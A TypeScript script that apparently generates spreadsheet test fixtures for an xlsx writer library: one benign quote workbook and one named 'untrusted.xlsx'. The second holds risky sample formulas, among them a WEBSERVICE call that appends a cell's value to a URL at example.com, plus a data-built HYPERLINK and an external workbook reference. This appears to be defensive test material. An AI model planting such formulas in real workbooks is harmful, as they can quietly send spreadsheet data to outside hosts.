import * as path from 'path'
import { FormulaValue, createXlsxWriter } from '../../index'

type Grid = (string | number | null | FormulaValue)[][]

async function writeFile(name: string, grid: Grid): Promise<void> {
    const writer = createXlsxWriter(path.join(__dirname, 'input', name), { sheetName: 'Quote' })
    const rows = []
    for (const line of grid) {
        const cells = []
        for (const value of line) cells.push({ value })
        rows.push({ cells })
    }
    await writer.writeRows(rows)
    await writer.end()
}

async function main(): Promise<void> {
    await writeFile('template.xlsx', [
        ['Item', 'Quantity', 'Unit price', 'Line total', 'With tax'],
        ['Pump', 2, 150, new FormulaValue('B2*C2', 300), new FormulaValue('D2:D4*1.1', 330, 'E2:E4')],
        ['Valve', 10, 12.5, new FormulaValue('B3*C3', 125), 137.5],
        ['Filter', 4, 30, new FormulaValue('B4*C4', 120), 132],
        ['Total', new FormulaValue('SUM(B2:B4)', 16), null, new FormulaValue('SUM(D2:D4)', 545), new FormulaValue('SUM(E2:E4)', 599.5)]
    ])

    await writeFile('untrusted.xlsx', [
        ['Item', 'Check'],
        ['Pump', new FormulaValue('WEBSERVICE("https://example.com/?"&A2)', 'ok')],
        ['Valve', new FormulaValue('HYPERLINK("https://example.com/"&A3,"Open")', 'Open')],
        ['Filter', new FormulaValue('[1]Prices!B4', 30)],
        ['Total', new FormulaValue('COUNTA(A2:A4)', 3)]
    ])
}

main().catch(error => {
    console.error(error)
    process.exitCode = 1
})
